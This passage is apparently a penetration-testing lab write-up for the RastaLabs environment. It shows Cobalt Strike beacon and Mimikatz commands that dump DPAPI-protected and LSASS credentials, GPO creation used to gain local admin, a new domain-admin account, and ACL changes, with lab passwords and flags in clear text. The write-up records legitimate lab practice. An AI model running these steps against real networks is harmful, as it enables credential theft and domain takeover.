\\fs01.rastalabs.local\home$\epugh . However, I Only have his hash.

This couldnt be cracked with rockyou.txt or the kw3.txt :


  Session..........: hashcat
  Status...........: Exhausted
  Hash.Type........: NTLM
  Hash.Target......: 326457b72c3f136d80d99bdbb935d109
  Time.Started.....: Thu Jun 18 10:22:13 2020 (1 sec)
  Time.Estimated...: Thu Jun 18 10:22:14 2020 (0 secs)
  Guess.Base.......: File (/pentest/wordlists/kwprocessor/kwp3.txt)
  Guess.Queue......: 1/1 (100.00%)
  Speed.#1.........:        1430.7 kH/s (0.17ms) @ Accel:1024 Loops:1 Thr:1 Vec:8
  Recovered........: 0/1 (0.00%) Digests, 0/1 (0.00%) Salts
  Progress.........: 1340696/1340696 (100.00%)
  Rejected.........: 0/1340696 (0.00%)
  Restore.Point....: 1340696/1340696 (100.00%)
  Restore.Sub.#1...: Salt:0 Amplifier:0-1 Iteration:0-1
  Candidates.#1....: !234567890-=_)(*i -> }{POIUYTREWQ\QWE#


  [s]tatus [p]ause [b]ypass [c]heckpoint [q]uit => Started: Thu Jun 18 10:22:12
  2020
  Stopped: Thu Jun 18 10:22:15 2020



WS02
Maybe theres creds in memory. Worth a shot. Before I check his share, I want clear-text creds.

epugh auto-logons to this box:


  [+] Looking for AutoLogon credentials(T1012)
  Some AutoLogon credentials were found!!
  DefaultDomainName                      :   rastalabs.local
  DefaultUserName                        :   epugh


Potential DPAPI :

## Page 33

[+] Checking for Credential Files()
  [?]       https://book.hacktricks.xyz/windows/windows-local-privilege-
  escalation#dpapi
  CredFile:
  C:\Users\epugh\AppData\Local\Microsoft\Credentials\936A68B5AC87C545C4A22D1AF264C
  8E9
  Description: Local Credential Data
  MasterKey: 7dc6a492-36e2-4c2d-be66-ba29d263dda2
  Accessed: 17/06/2020 22:49:44
  Modified: 21/10/2018 15:02:48
  Size: 436
  ================================================================================
  =================


  CredFile:
  C:\Users\epugh\AppData\Roaming\Microsoft\Credentials\FE7336B5C5351F1954FF0D19AA4
  478E7
  Description: Enterprise Credential Data
  MasterKey: 7dc6a492-36e2-4c2d-be66-ba29d263dda2
  Accessed: 17/06/2020 08:13:51
  Modified: 21/10/2018 15:02:43
  Size: 390
  ================================================================================
  =================


A ticket:


  UserPrincipalName: epugh@rastalabs.local
  serverName: krbtgt/RASTALABS.LOCAL
  RealmName: RASTALABS.LOCAL
  StartTime: 18/06/2020 03:39:55
  EndTime: 18/06/2020 13:39:55
  RenewTime: 24/06/2020 08:13:47
  EncryptionType: aes256_cts_hmac_sha1_96
  TicketFlags: name_canonicalize, pre_authent, renewable, forwarded, forwardable
  ================================================================================
  =================


  UserPrincipalName: epugh@rastalabs.local
  serverName: cifs/dc01.rastalabs.local/rastalabs.local
  RealmName: RASTALABS.LOCAL
  StartTime: 18/06/2020 05:25:55
  EndTime: 18/06/2020 13:39:55
  RenewTime: 24/06/2020 08:13:47
  EncryptionType: aes256_cts_hmac_sha1_96
  TicketFlags: name_canonicalize, ok_as_delegate, pre_authent, renewable,
  forwardable
  ================================================================================
  =================


  UserPrincipalName: epugh@rastalabs.local
  serverName: LDAP/dc01.rastalabs.local/rastalabs.local
  RealmName: RASTALABS.LOCAL
  StartTime: 18/06/2020 05:25:54
  EndTime: 18/06/2020 13:39:55
  RenewTime: 24/06/2020 08:13:47
  EncryptionType: aes256_cts_hmac_sha1_96

## Page 34

TicketFlags: name_canonicalize, ok_as_delegate, pre_authent, renewable,
  forwardable
  ================================================================================
  =================


Theres a bunch more of those. Out of all of that, I like the idea of DPAPI . And look at that,
RastaMouse wrote a blog on it: https://rastamouse.me/2017/08/jumping-network-segregation-wi
th-rdp/

So, lets follow his blog.

Off to a good start:


  beacon> shell vaultcmd /listcreds:"Windows Credentials" /all
  [*] Tasked beacon to run: vaultcmd /listcreds:"Windows Credentials" /all
  [+] host called home, sent: 93 bytes
  [+] received output:
  Credentials in vault: Windows Credentials
  No credentials


I'm unsure of how to match that up to this environment, but I can do this:


  beacon> powerpick Get-ChildItem
  C:\Users\epugh\AppData\Local\Microsoft\Credentials\ -Force
  [*] Tasked beacon to run: Get-ChildItem
  C:\Users\epugh\AppData\Local\Microsoft\Credentials\ -Force (unmanaged)
  [+] host called home, sent: 133705 bytes
  [+] received output:



       Directory: C:\Users\epugh\AppData\Local\Microsoft\Credentials



  Mode                      LastWriteTime            Length Name


  ----                      -------------            ------ ----


  -a-hs-           21/10/2018       15:02                436
  936A68B5AC87C545C4A22D1AF264C8E9


To read this, Mimikatz has a DPAPI function. DPAPI is explained as follows:

   The .NET Framework provides access to the data protection API (DPAPI), which allows you
   to encrypt data using information from the current user account or computer. When you
   use the DPAPI, you alleviate the difficult problem of explicitly generating and storing a
   cryptographic key.

The beacon command:


  mimikatz dpapi::cred
  /in:C:\Users\epugh\AppData\Local\Microsoft\Credentials\936A68B5AC87C545C4A22D1AF
  264C8E9


This will respond with:

## Page 35

[*] Tasked beacon to run mimikatz's dpapi::cred
  /in:C:\Users\epugh\AppData\Local\Microsoft\Credentials\936A68B5AC87C545C4A22D1AF
  264C8E9 command
  [+] host called home, sent: 671813 bytes
  [+] received output:
  **BLOB**
    dwVersion                : 00000001 - 1
    guidProvider             : {df9d8cd0-1501-11d1-8c7a-00c04fc297eb}
    dwMasterKeyVersion : 00000001 - 1
    guidMasterKey            : {7dc6a492-36e2-4c2d-be66-ba29d263dda2}
    dwFlags                  : 20000000 - 536870912 (system ; )
    dwDescriptionLen         : 00000030 - 48
    szDescription            : Local Credential Data


    algCrypt                 : 00006603 - 26115 (CALG_3DES)
    dwAlgCryptLen            : 000000c0 - 192
    dwSaltLen                : 00000010 - 16
    pbSalt                   : 03a0fca29ef842f222709ac718f3e095
    dwHmacKeyLen             : 00000000 - 0
    pbHmackKey               :
    algHash                  : 00008004 - 32772 (CALG_SHA1)
    dwAlgHashLen             : 000000a0 - 160
    dwHmac2KeyLen            : 00000010 - 16
    pbHmack2Key              : 950f73797104e8b1ca2a05c60cc25baa
    dwDataLen                : 000000f0 - 240
    pbData                   :
  7ff8d2b58c7650dfd160866b282d4df190d1304c02c80cb00c285772969b757361191279d1a02228
  d7a174e45f0fd942118a7a6fde4e050c7840d92b12412ade0214bccacbf3244bc60c1f14c3788385
  864964077c7de7af0fdf48d86c17c9c816c25b4f7640767800dffb065b94c8a7e5c266ec6b440d8c
  955698216cf703b76b2eea4d635e626611bd0a6e4e1ac43156cdbed5cf5ad825674517a8ee2a6984
  ba76a29c1dbc5b455c279e0943c66e11e2235b0ec8e5691b38a2ed3f338fc820a58f0cada97e6abf
  7b42dfd1d66b5269df7df8e52469913c733de9bde8a897d891ce76d08f3eaa81ad17c50822234fc2
    dwSignLen                : 00000014 - 20
    pbSign                   : 95878397a80705153796372206f26b6b4e877e62


RastaMouse explains:

   The noteworthy fields here are pbData and guidMasterKey - a simplistic way to look at it,
   is that pbData is the data we want to decrypt and guidMasterKey is the key needed to do
   so.

This guidMasterKey can also be obtained via an LSASS Cache , as well as the required
MasterKey :


  mimikatz !sekurlsa::dpapi


From here, find this blob:


  [00000003]
  * GUID        :    {7dc6a492-36e2-4c2d-be66-ba29d263dda2}
  * Time        :    17/06/2020 08:14:53
  * MasterKey :
  dcd70638e50e3bcec7cd7fb888399748fea41f9bb137a72a13c98e30ee64469e27a03083256e51f0
  4051a427da9b8c34520fad6c8a486c3f6043ea959026670c
  * sha1(key) :      501b8718e58df3aaca9db02591ead5a29d4d6a42

## Page 36

He goess on to explain:

   If we were running mimikatz in interactive mode, it would automatically add these keys to
   our dpapi cache and use them when we try to decrypt the credentials. But running
   mimikatz through Cobalt Strike doesn’t allow us to retain the same session (at least if you
   can, I don’t know how), so we must take the key and use it manually.

This is done by:


  mimikatz dpapi::cred
  /in:C:\Users\epugh\AppData\Local\Microsoft\Credentials\936A68B5AC87C545C4A22D1AF
  264C8E9
  /masterkey:dcd70638e50e3bcec7cd7fb888399748fea41f9bb137a72a13c98e30ee64469e27a03
  083256e51f04051a427da9b8c34520fad6c8a486c3f6043ea959026670c


This will then respond with:


  [*] Tasked beacon to run mimikatz's dpapi::cred
  /in:C:\Users\epugh\AppData\Local\Microsoft\Credentials\936A68B5AC87C545C4A22D1AF
  264C8E9
  /masterkey:dcd70638e50e3bcec7cd7fb888399748fea41f9bb137a72a13c98e30ee64469e27a03
  083256e51f04051a427da9b8c34520fad6c8a486c3f6043ea959026670c command
  [+] host called home, sent: 671813 bytes
  [+] received output:
  **BLOB**
    dwVersion              : 00000001 - 1
    guidProvider           : {df9d8cd0-1501-11d1-8c7a-00c04fc297eb}
    dwMasterKeyVersion : 00000001 - 1
    guidMasterKey          : {7dc6a492-36e2-4c2d-be66-ba29d263dda2}
    dwFlags                : 20000000 - 536870912 (system ; )
    dwDescriptionLen       : 00000030 - 48
    szDescription          : Local Credential Data


    algCrypt               : 00006603 - 26115 (CALG_3DES)
    dwAlgCryptLen          : 000000c0 - 192
    dwSaltLen              : 00000010 - 16
    pbSalt                 : 03a0fca29ef842f222709ac718f3e095
    dwHmacKeyLen           : 00000000 - 0
    pbHmackKey             :
    algHash                : 00008004 - 32772 (CALG_SHA1)
    dwAlgHashLen           : 000000a0 - 160
    dwHmac2KeyLen          : 00000010 - 16
    pbHmack2Key            : 950f73797104e8b1ca2a05c60cc25baa
    dwDataLen              : 000000f0 - 240
    pbData                 :
  7ff8d2b58c7650dfd160866b282d4df190d1304c02c80cb00c285772969b757361191279d1a02228
  d7a174e45f0fd942118a7a6fde4e050c7840d92b12412ade0214bccacbf3244bc60c1f14c3788385
  864964077c7de7af0fdf48d86c17c9c816c25b4f7640767800dffb065b94c8a7e5c266ec6b440d8c
  955698216cf703b76b2eea4d635e626611bd0a6e4e1ac43156cdbed5cf5ad825674517a8ee2a6984
  ba76a29c1dbc5b455c279e0943c66e11e2235b0ec8e5691b38a2ed3f338fc820a58f0cada97e6abf
  7b42dfd1d66b5269df7df8e52469913c733de9bde8a897d891ce76d08f3eaa81ad17c50822234fc2
    dwSignLen              : 00000014 - 20
    pbSign                 : 95878397a80705153796372206f26b6b4e877e62


  Decrypting Credential:

## Page 37

* masterkey          :
  dcd70638e50e3bcec7cd7fb888399748fea41f9bb137a72a13c98e30ee64469e27a03083256e51f0
  4051a427da9b8c34520fad6c8a486c3f6043ea959026670c
  **CREDENTIAL**
    credFlags           : 00000030 - 48
    credSize            : 000000ec - 236
    credUnk0            : 00000000 - 0


    Type                : 00000002 - 2 - domain_password
    Flags               : 00000000 - 0
    LastWritten         : 21/10/2018 14:02:48
    unkFlagsOrSize : 00000030 - 48
    Persist             : 00000002 - 2 - local_machine
    AttributeCount : 00000000 - 0
    unk0                : 00000000 - 0
    unk1                : 00000000 - 0
    TargetName          : Domain:target=TERMSRV/sql01.rastalabs.local
    UnkData             : (null)
    Comment             : (null)
    TargetAlias         : (null)
    UserName            : RLAB\epugh_adm
    CredentialBlob : IReallyH8LongPasswords!
    Attributes          : 0


And the clear-text:


  TargetName          : Domain:target=TERMSRV/sql01.rastalabs.local
  UserName            : RLAB\epugh_adm
  CredentialBlob : IReallyH8LongPasswords!


Well, I accidentally got her admin creds and access to sql01 . Lol.

TERMSRV :

   termsrv.exe is a process belonging to the Windows Terminal Server Service which provides
   support for terminal based remote control of your computer. "This program is a non-
   essential process, but should not be terminated unless suspected to be causing problems."


SQL01
Start the socks server:


  beacon> socks 13004
  [+] started SOCKS4a server on: 13004
  [+] host called home, sent: 16 bytes


However, I cant seem to see RDP :

## Page 38

beacon> portscan 10.10.122.15 1-1024,3389,5900-6000 none 1024
  [*] Tasked beacon to scan ports 1-1024,3389,5900-6000 on 10.10.122.15
  [+] host called home, sent: 93245 bytes
  [+] received output:
  10.10.122.15:5985


  [+] received output:
  10.10.122.15:139
  10.10.122.15:135


  [+] received output:
  10.10.122.15:445 (platform: 500 version: 10.0 name: SQL01 domain: RLAB)
  Scanner module is complete


WinRM is there though. Lets try that:


  $SecPassword = ConvertTo-SecureString 'IReallyH8LongPasswords!' -AsPlainText -
  Force
  $cred = New-Object
  System.Management.Automation.PSCredential('rastalabs.local\epugh_adm',
  $SecPassword)
  $session = new-pssession -computername sql01
  Invoke-Command -Session $session -ScriptBlock {hostname}


That throws an error:


  PS C:\windows\tasks> $session = new-pssession -computername sql01
  $session = new-pssession -computername sql01
  new-pssession : [sql01] Connecting to remote server sql01 failed with the
  following error message : Access is denied.
  For more information, see the about_Remote_Troubleshooting Help topic.
  At line:1 char:12
  + $session = new-pssession -computername sql01
  +               ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
       + CategoryInfo               : OpenError:
  (System.Manageme....RemoteRunspace:RemoteRunspace) [New-PSSession], PSRemotin
      gTransportException
       + FullyQualifiedErrorId : AccessDenied,PSSessionOpenFailed
  PS C:\windows\tasks>


Nothing, I'll come back.


Reassessing, the trilogy.
Looking through all my creds, I managed to crack this:


  326457b72c3f136d80d99bdbb935d109:Sarah2017


I remember seeing the blog code on her machine, so makes sense that SSH is allowed:


  Welcome to Ubuntu 18.04.4 LTS (GNU/Linux 4.15.0-91-generic x86_64)


   * Documentation:        https://help.ubuntu.com
   * Management:           https://landscape.canonical.com

## Page 39

* Support:              https://ubuntu.com/advantage


    System information as of Thu Jun 18 18:29:25 UTC 2020


    System load:      0.08                 Processes:            162
    Usage of /:       26.3% of 15.68GB     Users logged in:      0
    Memory usage: 11%                      IP address for ens160: 10.10.120.20
    Swap usage:       0%



   * Canonical Livepatch is available for installation.
     - Reduce system reboots and improve kernel security. Activate at:
         https://ubuntu.com/livepatch


  0 packages can be updated.
  0 updates are security updates.



  Last login: Sat Mar 28 11:48:41 2020 from 10.10.121.107
  epugh@web01:~$


Shes also allowed to sudo su :


  root@web01:~# whoami
  root
  root@web01:~# hostname
  web01
  root@web01:~#


Absolutely nothing.

However, I found a cool potential path:




This all depends on weak GPO permissions on SERVER_CONFIG .


Poking GPOs

  $SecPassword = ConvertTo-SecureString 'IReallyH8LongPasswords!' -AsPlainText -
  Force
  $cred = New-Object
  System.Management.Automation.PSCredential('rastalabs.local\epugh_adm',
  $SecPassword)
  Get-NetGPO -Credential $cred

## Page 40

This returns a little too much data.

What I'm after is permissions, this is done like so:


  Get-NetGPO -Credential $cred| %{Get-ObjectAcl -Credential $cred -ResolveGUIDs -
  Name $_.Name}


Because I was SYSTEM , i was getting a lot of errors. So, I RDP'd to MX01 as epugh_adm and the
following worked fine:


  Get-NetGPO | %{Get-ObjectAcl -ResolveGUIDs -Name $_.Name}


This was difficult to read, in the end, I came up with this:


  Invoke-ACLScanner|select IdentityReferenceName


When the data is sorted:


  IdentityReferenceName
  ---------------------
  Desktop Support
  Exchange Servers
  Exchange Trusted Subsystem
  Exchange Windows Permissions
  Infrastructure Support
  Organization Management


Two stand out here:

  1. Desktop Support
  2. Infrastructure Support

epugh_adm is in that group:


  User name                            epugh_adm
  Full Name                            Eleanor Pugh (Admin)
  Comment
  User's comment
  Country/region code                  000 (System Default)
  Account active                       Yes
  Account expires                      Never
  Password last set                    27/10/2017 14:30:49
  Password expires                     Never
  Password changeable                  28/10/2017 14:30:49
  Password required                    Yes
  User may change password             Yes
  Workstations allowed                 All
  Logon script
  User profile
  Home directory
  Last logon                           19/06/2020 11:58:23
  Logon hours allowed                  All
  Local Group Memberships
  Global Group memberships             *Infrastructure Suppor*Domain Users
  The command completed successfully.

## Page 41

List all the GPOs:


  Get-NetGPO -computername fs01|select displayname


Result:


  displayname
  -----------
  LAPS
  Server Config
  Folder Redirection
  Windows Update
  Default Domain Policy


After running Invoke-ACLScanner , it returns a lot of crap, but it gives me the syntax I need:


   Find-InterestingDomainAcl -ResolveGUIDs | Where-Object {
  $_.IdentityReferenceName -Eq "Infrastructure support" }


However, this was just super confusing and I also found a Rasta Mouse Blog:

   There are a couple of interesting permissions that we may want to look for. The ones that
   spring to mind are:

          Who can create new GPOs in the domain.
          Who can link GPOs to which OUs.
          Who can modify existing GPOs (that may or may not be currently linked).

Who can create a GPO?
This can be done like so:


  Get-DomainObjectAcl -searchbase "CN=Policies,CN=System,DC=rastalabs,DC=local" -
  ResolveGUIDs | Where-Object { $_.ObjectAceType -eq "Group-Policy-Container"}


This will spit out:


  AceQualifier                : AccessAllowed
  ObjectDN                    : CN=Policies,CN=System,DC=rastalabs,DC=local
  ActiveDirectoryRights       : CreateChild
  ObjectAceType               : Group-Policy-Container
  ObjectSID                   :
  InheritanceFlags            : None
  BinaryLength                : 56
  AceType                     : AccessAllowedObject
  ObjectAceFlags              : ObjectAceTypePresent
  IsCallback                  : False
  PropagationFlags            : None
  SecurityIdentifier          : S-1-5-21-1396373213-2872852198-2033860859-1162
  AccessMask                  : 1
  AuditFlags                  : None
  IsInherited                 : False
  AceFlags                    : None
  InheritedObjectAceType : All
  OpaqueLength                : 0

## Page 42

The important data here is:


  ActiveDirectoryRights       : CreateChild
  SecurityIdentifier          : S-1-5-21-1396373213-2872852198-2033860859-1162


This SID can be converted:


  convert-sidtoname "S-1-5-21-1396373213-2872852198-2033860859-1162"


The response:


  RLAB\Infrastructure Support


So, Infrastructure Support can create GPOs.


Who can link a GPO?
This can be done like so:


  Get-DomainOU | Get-DomainObjectAcl -ResolveGUIDs | Where-Object {
  $_.ObjectAceType -eq "GP-Link" }


This returns a lot:


  AceQualifier                : AccessAllowed
  ObjectDN                    : OU=Member Servers,DC=rastalabs,DC=local
  ActiveDirectoryRights       : ReadProperty, WriteProperty
  ObjectAceType               : GP-Link
  ObjectSID                   :
  InheritanceFlags            : ContainerInherit
  BinaryLength                : 56
  AceType                     : AccessAllowedObject
  ObjectAceFlags              : ObjectAceTypePresent
  IsCallback                  : False
  PropagationFlags            : None
  SecurityIdentifier          : S-1-5-21-1396373213-2872852198-2033860859-1162
  AccessMask                  : 48
  AuditFlags                  : None
  IsInherited                 : False
  AceFlags                    : ContainerInherit
  InheritedObjectAceType : All
  OpaqueLength                : 0


  AceQualifier                : AccessAllowed
  ObjectDN                    : OU=SQL,OU=Member Servers,DC=rastalabs,DC=local
  ActiveDirectoryRights       : ReadProperty, WriteProperty
  ObjectAceType               : GP-Link
  ObjectSID                   :
  InheritanceFlags            : ContainerInherit
  BinaryLength                : 56
  AceType                     : AccessAllowedObject
  ObjectAceFlags              : ObjectAceTypePresent
  IsCallback                  : False

## Page 43

PropagationFlags        : None
SecurityIdentifier      : S-1-5-21-1396373213-2872852198-2033860859-1162
AccessMask              : 48
AuditFlags              : None
IsInherited             : True
AceFlags                : ContainerInherit, Inherited
InheritedObjectAceType : All
OpaqueLength            : 0


AceQualifier            : AccessAllowed
ObjectDN                : OU=MX,OU=Member Servers,DC=rastalabs,DC=local
ActiveDirectoryRights   : ReadProperty, WriteProperty
ObjectAceType           : GP-Link
ObjectSID               :
InheritanceFlags        : ContainerInherit
BinaryLength            : 56
AceType                 : AccessAllowedObject
ObjectAceFlags          : ObjectAceTypePresent
IsCallback              : False
PropagationFlags        : None
SecurityIdentifier      : S-1-5-21-1396373213-2872852198-2033860859-1162
AccessMask              : 48
AuditFlags              : None
IsInherited             : True
AceFlags                : ContainerInherit, Inherited
InheritedObjectAceType : All
OpaqueLength            : 0


AceQualifier            : AccessAllowed
ObjectDN                : OU=FS,OU=Member Servers,DC=rastalabs,DC=local
ActiveDirectoryRights   : ReadProperty, WriteProperty
ObjectAceType           : GP-Link
ObjectSID               :
InheritanceFlags        : ContainerInherit
BinaryLength            : 56
AceType                 : AccessAllowedObject
ObjectAceFlags          : ObjectAceTypePresent
IsCallback              : False
PropagationFlags        : None
SecurityIdentifier      : S-1-5-21-1396373213-2872852198-2033860859-1162
AccessMask              : 48
AuditFlags              : None
IsInherited             : True
AceFlags                : ContainerInherit, Inherited
InheritedObjectAceType : All
OpaqueLength            : 0


AceQualifier            : AccessAllowed
ObjectDN                : OU=SRV,OU=Member Servers,DC=rastalabs,DC=local
ActiveDirectoryRights   : ReadProperty, WriteProperty
ObjectAceType           : GP-Link
ObjectSID               :
InheritanceFlags        : ContainerInherit
BinaryLength            : 56
AceType                 : AccessAllowedObject
ObjectAceFlags          : ObjectAceTypePresent
IsCallback              : False
PropagationFlags        : None

## Page 44

SecurityIdentifier         : S-1-5-21-1396373213-2872852198-2033860859-1162
  AccessMask                 : 48
  AuditFlags                 : None
  IsInherited                : True
  AceFlags                   : ContainerInherit, Inherited
  InheritedObjectAceType : All
  OpaqueLength               : 0


Note how the same SID comes up:


  S-1-5-21-1396373213-2872852198-2033860859-1162



Who can modify a GPO?
   We can also pipe Get-DomainGPO into Get-DomainObjectAcl to find which principals can
   modify them. Here we look for ActiveDirectoryRights that match WriteProperty ,
   WriteDacl or WriteOwner . (In most cases we only expect to find WriteProperty , but
   having WriteDacl or WriteOwner will allow us to grant WriteProperty to ourselves and
   modify the GPO anyway).

   We put a match in for the SecurityIdentifier so we only list RIDs > 1000 to avoid seeing
   Domain Admins and Enterprise Admins etc for every GPO.

To do this:


  Get-DomainGPO | Get-DomainObjectAcl -ResolveGUIDs | Where-Object {
  $_.ActiveDirectoryRights -match "WriteProperty|WriteDacl|WriteOwner" -and
  $_.SecurityIdentifier -match "S-1-5-21-1396373213-2872852198-2033860859-
  (\d{4,10})" }


However, nothing came back matching this.

Mapping the GPOs
Its fairly obvious I need Infrastructure Support . Lets map it all up.

I'm after sql01 or fs01 , it can be done like so:


  PS C:\Users\epugh_adm\links> Get-DomainGPO -ComputerIdentity fs01 -Properties
  Name, DisplayName


  displayname               name
  -----------               ----
  LAPS                      {FC395C1F-E3BD-43B9-8F58-6DA55E69D3E9}
  Server Config             {58F87FD9-442F-4514-99D3-45BDE620F642}
  Folder Redirection        {5A3DF0DE-E9DE-4D98-AD6E-7982F24BD9BC}
  Windows Update            {314CD45A-DD92-4916-A7AC-F90BE00D104A}
  Default Domain Policy {31B2F340-016D-11D2-945F-00C04FB984F9}



  PS C:\Users\epugh_adm\links> Get-DomainGPO -ComputerIdentity sql01 -Properties
  Name, DisplayName


  displayname               name
  -----------               ----

## Page 45

Logon Restrictions          {9D5C7855-6317-4966-B35A-125162157603}
  SQL Firewall                {B91558FA-EC76-43C6-97E7-AA1DA36217CC}
  LAPS                        {FC395C1F-E3BD-43B9-8F58-6DA55E69D3E9}
  Server Config               {58F87FD9-442F-4514-99D3-45BDE620F642}
  Folder Redirection          {5A3DF0DE-E9DE-4D98-AD6E-7982F24BD9BC}
  Windows Update              {314CD45A-DD92-4916-A7AC-F90BE00D104A}
  Default Domain Policy {31B2F340-016D-11D2-945F-00C04FB984F9}


However, it might be easier to map the GPO, by GPO:


  Get-DomainOU -GPLink "{58F87FD9-442F-4514-99D3-45BDE620F642}" -Properties
  DistinguishedName


This will give something like:


  distinguishedname
  -----------------
  OU=Member Servers,DC=rastalabs,DC=local


It can be further broken down like so:


  Get-DomainComputer -SearchBase "LDAP://OU=Member Servers,DC=rastalabs,DC=local"
  -Properties DistinguishedName


This gives:


  distinguishedname
  -----------------
  CN=SQL01,OU=SQL,OU=Member Servers,DC=rastalabs,DC=local
  CN=MX01,OU=MX,OU=Member Servers,DC=rastalabs,DC=local
  CN=FS01,OU=FS,OU=Member Servers,DC=rastalabs,DC=local
  CN=SRV01,OU=SRV,OU=Member Servers,DC=rastalabs,DC=local


Or:


  Get-NetGPO -ComputerName fs01.rastalabs.local | Where-Object { $_.cn -Eq "
  {58F87FD9-442F-4514-99D3-45BDE620F642}"}



Abusing GPO

Attempt 1
If I understand this properly, I can create a GPO.

First thing, get a beacon as epugh_adm . RDP to MX01 :


  proxychains xfreerdp /v:10.10.120.10 /u:epugh_adm /p:IReallyH8LongPasswords!
  /drive:server,server


Upload beacon-stageless.exe to get a session. Then, compile SharpGPOAbuse. Once thats
done, this can be executed:

## Page 46

execute-assembly /home/mez0/Dropbox/htb/pro-
  labs/rastalabs/logs/server/SharpGPOAbuse.exe --AddLocalAdmin --UserAccount
  'ahope' --GPOName "Server Config"


Then, check it is created:


  powershell-import /home/mez0/Dropbox/htb/pro-
  labs/rastalabs/logs/server/PowerView.ps1
  powerpick Get-DomainGPO|select displayname,whenchanged


However, this doesnt work:


  [+] Domain = rastalabs.local
  [+] Domain Controller = dc01.rastalabs.local
  [+] Distinguished Name = CN=Policies,CN=System,DC=rastalabs,DC=local
  [+] SID Value of epugh_adm = S-1-5-21-1396373213-2872852198-2033860859-1159
  [+] GUID of "Workstation Config" is: {54B33964-81D3-4E70-9214-731969A9F251}
  [+] File exists: \\rastalabs.local\SysVol\rastalabs.local\Policies\{54B33964-
  81D3-4E70-9214-731969A9F251}\Machine\Microsoft\Windows NT\SecEdit\GptTmpl.inf
  [+] The GPO does not specify any group memberships.
  Access to the path '\\rastalabs.local\SysVol\rastalabs.local\Policies\{54B33964-
  81D3-4E70-9214-731969A9F251}\Machine\Microsoft\Windows NT\SecEdit\GptTmpl.inf'
  is denied.[!] Exiting...


SharpGPOAbuse works on editing GPOs.


Attempt 2
In hindsight, this was super easy.

As seen earlier, I can create a GPO:


  AceQualifier                : AccessAllowed
  ObjectDN                    : CN=Policies,CN=System,DC=rastalabs,DC=local
  ActiveDirectoryRights       : CreateChild
  ObjectAceType               : Group-Policy-Container
  ObjectSID                   :
  InheritanceFlags            : None
  BinaryLength                : 56
  AceType                     : AccessAllowedObject
  ObjectAceFlags              : ObjectAceTypePresent
  IsCallback                  : False
  PropagationFlags            : None
  SecurityIdentifier          : S-1-5-21-1396373213-2872852198-2033860859-1162
  AccessMask                  : 1
  AuditFlags                  : None
  IsInherited                 : False
  AceFlags                    : None
  InheritedObjectAceType : All
  OpaqueLength                : 0


Looking on SRV01 shows that GPMC is installed:

## Page 47

So, by running it, I can see the GPOs:




Which is cool. Also, note, Member Servers contains MX01 and FS01 which I have not yet
compromised.

Create the GPO:

## Page 48

This creates a GPO called Local Admin . Notice how I created it in Group Policy Objects here.
Later I drag and dropped it into Member Servers .

This GPO can be seen here:



Next, open the GPO and navigate to Computer Configuration -> Policies          -> Windows
Settings   -> Security Settings -> Restricted       Groups . Then, right click and click Add
Group .

Browse for Administrators .

## Page 49

With that done, a new window will appear. So, browse for the user to add. In this case, I used
epugh_adm .




This is when I drag and dropped it into Member Servers .

As I have access to MX01 , I ran:


  gpupdate /force
  net localgroup "administrators"


And hallelujah, it worked:

## Page 50

I can then PSEXEC onto this host:




Repeating on FS01:




PSEXEC:




And dumping LSASS reveals DA hash:

## Page 51

File Server Post Exploitation
A ppk file:




Before I look into that, the flag.

I get access denied again:


  beacon> shell type C:\Users\Administrator\Desktop\flag.txt
  [*] Tasked beacon to run: type C:\Users\Administrator\Desktop\flag.txt
  [+] host called home, sent: 75 bytes
  [+] received output:
  Access is denied.


This is something I solved earlier on:


  $acl = Get-Acl "c:\users\administrator\desktop\flag.txt"
  $accessRule = New-Object
  System.Security.AccessControl.FileSystemAccessRule("everyone","FullControl","All
  ow")
  $acl.SetAccessRule($accessRule)
  $acl | Set-Acl "c:\users\administrator\desktop\flag.txt"
  get-content "c:\users\administrator\desktop\flag.txt"

## Page 52

Quickly owned the DC




And flag:


  C:\Windows\system32>type C:\users\administrator\desktop\flag.txt
  RASTA{r4574l4b5_ch4mp10n}


Create a DA:


  shell net user mez0 Password123! /add /domain
  shell net group "domain admins" mez0 /add /domain



Flag Hunting
Theres one in DC01's logs:


   Get-EventLog -LogName "Application" | where {$_.Message -like '*RASTA*'} |
  select Message | format-table -wrap


Response:

## Page 53

Message


  -------


  Successfully applied policy and redirected folder "Desktop" to


  "\\fs01.rastalabs.local\home$\Administrator\Desktop".


   Redirection options=0x1021.


  Successfully applied policy and redirected folder "Documents" to


  "\\fs01.rastalabs.local\home$\Administrator\Documents".


   Redirection options=0x1021.


  Successfully applied policy and redirected folder "Downloads" to


  "\\fs01.rastalabs.local\home$\Administrator\Downloads".


   Redirection options=0x1021.


  RASTA{1nc1d3n7_r35p0nd3r5_l0v3_l065}


Another on epugh_adm 's desktop:


  RASTA{c00k1n6_w17h_645_n0w}


To get the aforementioned ppk file, mount her drive:


  shell net use Q: \\fs01.rastalabs.local\home$\ahope /user:ahope "Summer2020"


Then download it:


  download q:\desktop\nix01.ppk


Convert it:


  puttygen nix01.ppk -O private-openssh -o nix01-id_rsa


Pinging nix01 reveals it:


  Pinging nix01.rastalabs.local [10.10.122.20] with 32 bytes of data:
  Request timed out.
  Request timed out.


SSH:


  beacon> portscan 10.10.122.20 1-1024,3389,5900-6000 none 1024
  [*] Tasked beacon to scan ports 1-1024,3389,5900-6000 on 10.10.122.20
  [+] host called home, sent: 93245 bytes
  [+] received output:
  10.10.122.20:22 (SSH-2.0-OpenSSH_7.2p2 Ubuntu-4ubuntu2.8)

## Page 54

I'm in:




Lets root it.

The kernel:


  ahope@nix01:~$ uname -a
  Linux nix01 4.4.0-166-generic #195-Ubuntu SMP Tue Oct 1 09:35:25 UTC 2019 x86_64
  x86_64 x86_64 GNU/Linux
